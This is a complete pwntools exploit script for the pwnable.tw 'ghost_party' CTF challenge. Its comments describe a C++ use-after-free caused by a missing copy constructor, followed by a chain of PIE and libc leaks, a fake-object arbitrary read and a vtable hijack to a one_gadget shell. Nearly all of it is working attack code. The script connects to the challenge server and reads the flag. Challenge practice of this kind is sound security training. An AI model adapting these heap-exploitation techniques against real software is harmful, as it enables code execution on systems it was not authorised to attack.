#!/usr/bin/env python3
# pwnable.tw - ghost_party
# C++ polymorphic ghost manager, glibc 2.23, PIE, Full RELRO, NX, canary.
#
# Bug: Vampire has a raw `char *blood` but no copy constructor. `speaking(T ghost)`
# takes the ghost by value, so when `smalllist()` option 3 runs, the temporary copy
# shares `blood`; its destructor does `delete[] blood`, leaving the original
# Vampire's `blood` dangling (UAF / double free).
#
# Exploit chain:
#   1. Vampire(blood=0x5f) + option 3  -> blood chunk freed (0x70 fastbin)
#   2. Add Werewolf (0x60 object)       -> reuses the freed blood chunk
#   3. showinfo(0)                     -> Blood leak == Werewolf vtable -> PIE
#   4. rmghost(0)                      -> ~Vampire frees Werewolf object (dangling
#                                         Werewolf pointer stays in ghostlist)
#   5. Add Mummy with msg length 0x5f   -> msg std::string buffer (0x60) reuses
#                                         the Werewolf chunk -> fake Ghost object
#      Fake object sets `name` to an arbitrary address; listghost() prints
#      getname() -> arbitrary read.
#   6. read ghostlist._M_start -> heap, then read that array -> address of the
#      overlapping chunk (exact fake-object address)
#   7. read GOT[__libc_start_main] -> libc base
#   8. Rebuild fake object with vtable -> fake vtable in same chunk, ghostinfo
#      slot = one_gadget, then showinfo(0) -> shell.
from pwn import *
import sys, enum, os

context(arch='amd64', os='linux', log_level='debug' if '-d' in sys.argv else 'info')

BIN = './ghostparty'
ROOT = '/home/folly/ctf/pwnable.tw/stupid_boss/run/root'
LD = ROOT + '/lib/x86_64-linux-gnu/ld-2.23.so'
LIBPATH = ('./run:' + ROOT + '/lib/x86_64-linux-gnu:' +
           ROOT + '/usr/lib/x86_64-linux-gnu')

binary = ELF(BIN, checksec=False)
libc = ELF('libc_64.so.6', checksec=False)

# binary (PIE-relative) offsets
WEREWOLF_VTABLE_OFF = 0x210b98
GHOSTLIST_OFF      = 0x211030   # &ghostlist (vector object; first qword = _M_start)
LIBC_START_MAIN_GOT = 0x210e90
LIBC_START_MAIN_OFF = 0x20740   # __libc_start_main offset in libc_64.so.6

ONE_GADGETS = [0x45216, 0x4526a, 0xef6c4, 0xf0567]

def start():
    if len(sys.argv) >= 2 and sys.argv[1] == '-r':
        return remote('chall.pwnable.tw', 10401)
    return process([LD, '--library-path', LIBPATH, BIN])

p = start()

def sl(x, r=b''):
    if r:
        p.sendlineafter(r, x)
    else:
        p.sendline(x)

def selchoice(n):
    sl(str(n).encode(), b'Your choice :')

def showinfo(idx):
    selchoice(2)
    sl(str(idx).encode(), b'show in the party :')

def rmghost(idx, synced=False):
    # synced=True when the main-menu prompt was already consumed (after a leak)
    if synced:
        p.sendline(b'4')
    else:
        selchoice(4)
    sl(str(idx).encode(), b'remove from the party :')

def add_vampire(blood, small=1, name=b'1', age=b'1', msg=b'1'):
    sl(b'1', b'Your choice :')
    sl(name, b'Name : ')
    sl(age, b'Age : ')
    sl(msg, b'Message : ')
    sl(b'7', b'Choose a type of ghost :')
    sl(blood, b'Add blood :')
    sl(str(small).encode(), b'Your choice : ')

def add_werewolf(trans=b'0', small=1, name=b'1', age=b'1', msg=b'1'):
    sl(b'1', b'Your choice :')
    sl(name, b'Name : ')
    sl(age, b'Age : ')
    sl(msg, b'Message : ')
    sl(b'1', b'Choose a type of ghost :')
    sl(trans, b'Full moon ? (1:yes/0:no):')
    sl(str(small).encode(), b'Your choice : ')

def add_mummy(bandage=b'A', small=1, name=b'1', age=b'1', msg=b'1'):
    sl(b'1', b'Your choice :')
    sl(name, b'Name : ')
    sl(age, b'Age : ')
    sl(msg, b'Message : ')
    sl(b'5', b'Choose a type of ghost :')
    sl(bandage, b'Commit on bandage :')
    sl(str(small).encode(), b'Your choice : ')

def leak_from_list():
    """Trigger listghost() and read the bytes printed as ghost[0]'s name."""
    selchoice(2)
    p.recvuntil(b' : ')          # "0. " + empty type + " : "
    data = p.recvline().rstrip(b'\n')
    p.sendline(b'-1')           # abort showinfo with an invalid index
    p.recvuntil(b'Your choice :')
    return u64(data.ljust(8, b'\x00'))

def fake_msg(name_addr, vtable=0, tail=b''):
    """0x5f-byte fake Ghost object: vtable, age, name, type(ptr,len)."""
    msg  = p64(vtable)
    msg += p64(0)
    msg += p64(name_addr)
    msg += p64(0) + p64(0)
    msg += tail
    assert len(msg) <= 0x5f
    return msg.ljust(0x5f, b'A')

# --- stage 1: PIE leak -------------------------------------------------------
add_vampire(b'A' * 0x5f, small=3)          # blood freed by the by-value copy dtor
add_werewolf(trans=b'0', small=1)          # Werewolf object reuses blood chunk
showinfo(0)
p.recvuntil(b'Blood : ')
w_vtable = u64(p.recvline().rstrip(b'\n').ljust(8, b'\x00'))
pie = w_vtable - WEREWOLF_VTABLE_OFF
log.success(f'werewolf vtable: {hex(w_vtable)}  PIE: {hex(pie)}')

# --- stage 2: free the Werewolf object through ~Vampire ----------------------
rmghost(0)                                 # ghostlist[0] still -> freed Werewolf

# --- stage 3: overlap it with a Mummy msg string (0x60) ----------------------
add_mummy(msg=fake_msg(pie + GHOSTLIST_OFF))          # fake object, name = &ghostlist
heap_vec = leak_from_list()
log.success(f'ghostlist._M_start: {hex(heap_vec)}')

rmghost(1, synced=True)                               # drop Mummy, chunk free again
add_mummy(msg=fake_msg(heap_vec))                      # name = vector array
overlap = leak_from_list()
log.success(f'overlapping chunk (Werewolf/msg): {hex(overlap)}')

# --- stage 4: libc leak via __libc_start_main GOT ----------------------------
rmghost(1, synced=True)
add_mummy(msg=fake_msg(pie + LIBC_START_MAIN_GOT))
libc_start_main = leak_from_list()
libc_base = libc_start_main - LIBC_START_MAIN_OFF
log.success(f'__libc_start_main: {hex(libc_start_main)}  libc: {hex(libc_base)}')

# --- stage 5: vtable hijack --------------------------------------------------
# The 0x70 fastbin alternates between two chunks across Mummy cycles, so after
# the libc-leak cycle the dangling Werewolf chunk may be the one that gets freed
# as the temporary `message` string instead of staying alive as the Mummy's
# `msg`. One throwaway Mummy cycle restores the parity where `msg` == overlap.
rmghost(1, synced=True)
add_mummy(msg=fake_msg(overlap + 0x40, tail=b'\x00'))  # throwaway, flips fastbin parity
rmghost(1)

# fake object lives at `overlap`; its first 0x28 bytes are the object header,
# the fake vtable is placed right after it (overlap + 0x28).
fake_vtable_addr = overlap + 0x28
one_gadget = libc_base + ONE_GADGETS[2]
log.info(f'fake vtable: {hex(fake_vtable_addr)}  one_gadget: {hex(one_gadget)}')

tail = p64(0) + p64(0) + p64(one_gadget) + b'\x00'
# name -> a null byte inside our own chunk, so listghost prints nothing
add_mummy(msg=fake_msg(overlap + 0x40, vtable=fake_vtable_addr, tail=tail))

selchoice(2)                               # listghost(), then showinfo(0)
sl(b'0', b'show in the party :')
p.recvuntil(b'>-----GHOST INFO-----<')
if len(sys.argv) >= 2 and sys.argv[1] == '-r':
    p.sendline(b'echo SHELL_OK; id; cat /home/ghostparty/flag; exit')
else:
    p.sendline(b'echo SHELL_OK; id; exit')
data = p.recvall(timeout=3)
print(data.decode(errors='replace'))
if b'SHELL_OK' not in data:
    log.failure('no shell')
p.interactive()
